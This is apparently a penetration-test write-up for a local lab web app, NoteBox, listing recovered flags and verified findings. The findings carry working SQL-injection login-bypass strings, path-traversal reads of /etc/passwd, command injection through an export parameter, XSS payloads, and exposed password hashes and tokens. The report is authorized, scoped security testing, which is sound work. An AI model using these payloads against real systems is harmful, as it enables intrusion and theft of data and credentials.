# NoteBox (http://127.0.0.1:8790) — Black-box penetration test findings

Scope: only http://127.0.0.1:8790 (authorized local lab). Every raw request/response referenced below is saved in `evidence/`.
Server banner: `Server: NoteBox/0.9 Python/3.13.2`; `GET /health` → `{"status":"ok","service":"notebox","version":"0.9.0"}`.

## Flags recovered (verified via HTTP evidence)

| Flag | Where obtained | Evidence |
|---|---|---|
| `RB{SQLI_ADMIN_BYPASS}` | SQLi login → GET /admin | 15_admin_page_as_sqli_admin.txt |
| `RB{IDOR_ADMIN_NOTE}` | GET /api/notes/5 (no auth) | 47_api_note5_alice_200.txt, 06_idor_api_notes_noauth.txt |
| `RB{PATH_TRAVERSAL_SECRET}` | GET /files?name=../secret.txt | 41_path_traversal_relative.txt, 38_path_traversal_secret_txt.txt |
| `RB{CMD_INJECTION}` | GET /notes/1/export?fmt=txt;cat .../data/cmd_secret.txt | 42_cmdi_read_flag.txt, 39_path_traversal_cmd_secret_txt.txt |
| `RB{ADMIN_API_NO_AUTH}` | GET /api/admin/users (no auth) — admin api_token | recon_api_admin_users.txt, 50_admin_api_users_as_alice.txt |
| `RB{DEBUG_LEAK}` | GET /debug — secret_key | recon_debug.txt |

## Verified findings

### F1 — SQL injection in login → admin authentication bypass (Authentication)
- Endpoint: `POST /login` (form or JSON: username, password)
- Payload: `username=admin' --` & `password=wrongpass` (also `username=' OR 1=1 --`, `admin'/*`)
- Response: `HTTP 200` · `{"ok": true, "user": "admin", "role": "admin", "redirect": "/notes"}` + `Set-Cookie: sid=...; Path=/`
- Impact proof: `GET /admin` with that sid → 200, body contains `Admin secret: <code>RB{SQLI_ADMIN_BYPASS}</code>`.
- Evidence: `12_sqli_login.txt`, `14_login_sqli_admin.txt`, `15_admin_page_as_sqli_admin.txt`, `49_sqli_login_json.txt`
- Negative controls: `username=' OR '1'='1` → 401; `admin/admin` → 401; valid `alice/alicepw123` → 200 user=alice.
- Extra: malformed username `'` → `400 {"ok":false,"error":"sql error","detail":"unrecognized token: \"2d711642...\""}` (verbose SQL error leak, `43_sqli_error_leak.txt`). Session cookie `Set-Cookie: sid=...; Path=/` lacks HttpOnly/SameSite (`03_login_alice.txt`).

### F2 — Broken access control / IDOR (BOLA) on note JSON API (unauthenticated read of all notes)
- Endpoint: `GET /api/notes/<id>` (no session required, no ownership check)
- Payload: `GET /api/notes/5`
- Response: `HTTP 200` · `{"id": 5, "owner": "admin", "title": "Admin recovery note", "body": "RB{IDOR_ADMIN_NOTE} — rotate the service tokens after the audit.", "created": "2026-12-22"}`
- Also: `/api/notes/1..6` all 200 without auth: note 3 = bob's Wi-Fi (`SSID: BobNet / password: hunter2-not-real`), notes 1/2 alice, note 4 bob, note 6 carol.
- Negative controls (same app enforces ownership on HTML routes): `GET /notes/5` as alice → 403; `GET /notes/5` unauth → 302 /login; `GET /notes/5/export` as alice → 403; `POST /notes/5/delete` as alice → 403; `GET /api/notes` unauth → 401.
- Evidence: `06_idor_api_notes_noauth.txt`, `47_api_note5_alice_200.txt`, `07_idor_notes_html_alice.txt`, `46_delete_note5_alice_403.txt`, `09_export_note5_alice_upper.txt`, `08_export_note5_noauth.txt`, `recon_api_notes.txt`

### F3 — Path traversal / arbitrary file read in `/files`
- Endpoint: `GET /files?name=<name>`
- Payload: `GET /files?name=../secret.txt` → `HTTP 200` · body `RB{PATH_TRAVERSAL_SECRET}`
- Also verified: `name=../cmd_secret.txt` → `RB{CMD_INJECTION}`; `name=../../versions/notebox_v0.py` → full app source (24,938 bytes); `name=/etc/passwd` → 200, 7,868 bytes; `name=/etc/hosts` → 200; absolute `/Users/ks_128/Documents/modelfw_demo/redblue-lab/app/data/secret.txt` → 200 flag.
- Baseline: `name=readme.txt` → 200 (legit). `name=does-not-exist.txt` → 404.
- Evidence: `41_path_traversal_relative.txt`, `38_path_traversal_secret_txt.txt`, `39_path_traversal_cmd_secret_txt.txt`, `25_path_traversal_etc_passwd.txt`, `26_path_traversal_etc_hosts.txt`, `36_source_notebox_v0_via_traversal.txt`, `01_readme.txt`, `54_traversal_nonexistent.txt`

### F4 — OS command injection in note export `fmt` parameter
- Endpoint: `GET /notes/<id>/export?fmt=<payload>` (as alice, own note 1)
- Payload: `GET /notes/1/export?fmt=txt;id`
- Response: `HTTP 200` · `uid=501(ks_128) gid=20(staff) groups=20(staff),12(everyone),61(localaccounts),79(_appserverusr),80(admin),81(_appserveradm),98(_lpadmin),33(_appstore),100(_lpoperator),204(_developer),250(_analyticsusers),395(com.apple.access_ftp),398(com.apple.access_screensharing),399(com.apple.access_ssh),400(com.apple.access_remote_ae),701(com.apple.sharepoint.group.1)`
- Also: `fmt=txt;whoami` → `ks_128`; `fmt=txt;uname -a` → `Darwin ks-128deMacBook-Air.local 21.6.0 ...`; `fmt=txt;cat /Users/ks_128/Documents/modelfw_demo/redblue-lab/app/data/cmd_secret.txt` → `RB{CMD_INJECTION}`; `fmt=bogus` → `/bin/sh: bogus: command not found`; `fmt=$(id)` → `/bin/sh: uid=501(ks_128): command not found`.
- Negative controls: `fmt=txt` → only note body; unauth export → 302 /login; other user's note export as alice → 403.
- Evidence: `29_cmdi_txt_id.txt`, `31_cmdi_whoami.txt`, `30_cmdi_uname.txt`, `42_cmdi_read_flag.txt`, `28_export_fmt_injection.txt`, `32_export_negative_control_txt.txt`, `08_export_note5_noauth.txt`, `09_export_note5_alice_upper.txt`

### F5 — Reflected XSS in `/search`
- Endpoint: `GET /search?q=<payload>` (works without login)
- Payload: `q=<script>alert(1)</script>`
- Response: `HTTP 200`, raw unescaped output: `<input name="q" value="<script>alert(1)</script>">` and `<p>Results for: <script>alert(1)</script></p>`
- Attribute-break variant: `q="><svg/onload=alert(1)>` → `<input name="q" value=""><svg/onload=alert(1)>">`
- Evidence: `16_xss_reflected_search.txt`, `17_xss_reflected_search_attr.txt`

### F6 — Stored XSS in notes
- Endpoint: `POST /notes` (title, body) then `GET /notes/<id>`, `GET /notes`, `GET /search`
- Payload (as alice): `title=<script>alert("stored-xss-title")</script>`, `body=<img src=x onerror=alert("stored-xss-body")>` → 200 `{"ok": true, "id": 7, "url": "/notes/7"}`
- Proof: `GET /notes/7` renders raw `<h1><script>alert("stored-xss-title")</script></h1>` and `<div><img src=x onerror=alert("stored-xss-body")></div>`; `/notes` list renders the raw title in `<a href="/notes/7">...`; `GET /search?q=stored-xss` (as alice) returns the raw `<script>` title.
- Evidence: `19_stored_xss_create.txt`, `20_notes_after_xss_create.txt`, `21_stored_xss_note7_render.txt`, `45_search_alice_stored_xss.txt`, `23_stored_xss_api_note7.txt`

### F7 — Missing authorization on admin API `/api/admin/users`
- Endpoint: `GET /api/admin/users`
- Payload: none (no cookie/session); also returns 200 with a regular `alice` cookie (no role check).
- Response: `HTTP 200` · JSON array of all 4 users with id/username/role/email/password_hash/api_token; admin `api_token` = `RB{ADMIN_API_NO_AUTH}`.
- Negative controls: `GET /admin` unauth → 302 /login; `GET /admin` as alice → 403 Forbidden; `GET /api/notes` unauth → 401.
- Evidence: `recon_api_admin_users.txt`, `50_admin_api_users_as_alice.txt`, `55_admin_negative_controls.txt`, `recon_admin.txt`, `11_admin_alice.txt`

### F8 — Information disclosure via `/debug`
- Endpoint: `GET /debug` (unauthenticated) → `HTTP 200`
- Body: `{"debug": true, "app": "notebox", "version": "0.9.0", "secret_key": "RB{DEBUG_LEAK}", "database": "sqlite://:memory:", "session_count": 0, "users": [{"id":1,"username":"admin","role":"admin"},...], "note_count": 6, "python": "3.13.2", "cwd": "/Users/ks_128/Documents/modelfw_demo", "routes": [...]}`
- Leaks: secret key, absolute cwd, Python version, usernames/roles, note count, route list.
- Evidence: `recon_debug.txt`

### F9 — Information disclosure: unsalted SHA-256 password hashes + API tokens
- Endpoint: `GET /api/admin/users`
- Body exposes `password_hash` for admin/alice/bob/carol and `api_token` for each.
- Verified: leaked alice hash `a2ffdea4c2b348af09ef095df9bc615916d651dfdfce192e147f3cde18405e63` == `sha256("alicepw123")` → unsalted fast hash, offline-crackable.
- Also: verbose SQL error detail leaks hash of supplied password (`43_sqli_error_leak.txt`); `Server:` header and `/health` disclose NoteBox/0.9 + Python/3.13.2.
- Evidence: `recon_api_admin_users.txt`, `48_hash_check.txt`, `43_sqli_error_leak.txt`, `recon_health.txt`

### Other observation
- `POST /reset` is unauthenticated (documented lab reset; not invoked to avoid wiping shared lab state).
- No login rate limiting/lockout observed: 5 bad logins → 401 each, then valid login → 200 (`51_no_rate_limit.txt`).

## Tried, did not work (negative controls)
- Search SQLi: `q=' OR '1'='1`, `q=coffee' OR '1'='1`, `q=%' OR 1=1 --`, `q=coffee' UNION SELECT 1,2,3,4,5 --` → treated literally / `(no notes matched)`; unauthenticated search returns empty; search is parameterized and owner-scoped (`13_sqli_search.txt`, `44_search_alice_baseline.txt`, `53_search_sqli_alice_negative.txt`, `recon_search_q_coffee.txt`).
- Note-id SQLi: `GET /api/notes/1 OR 1=1` → 400 `{"error": "bad note id"}` (`52_sqli_note_id_probe.txt`).
- Login SQLi `' OR '1'='1` (unbalanced) → 401 (`12_sqli_login.txt`).
- Ownership checks on HTML notes/export/delete enforced (403/302) — see F2/F4 negative controls.
- `/admin` role check enforced (302 unauth / 403 alice) — see F7.
- `/api/notes` list unauth → 401; `/notes` unauth → 302.
- Encoded traversal variants at wrong depth (`..%2f..`, `....//`, double-encoded) → 404 (not needed; plain `../` and absolute paths work) (`24_path_traversal_files.txt`, `54_traversal_nonexistent.txt`).
- Weak admin password guesses (`admin/admin`) → 401; admin hash not cracked with guesses (SQLi makes it unnecessary).
- `../../../../../../etc/passwd` from files dir → 404 because path depth lands in `/Users/ks_128/etc/passwd`, not `/etc/passwd` (not a filter; 9 `../` or absolute path returns `/etc/passwd`).
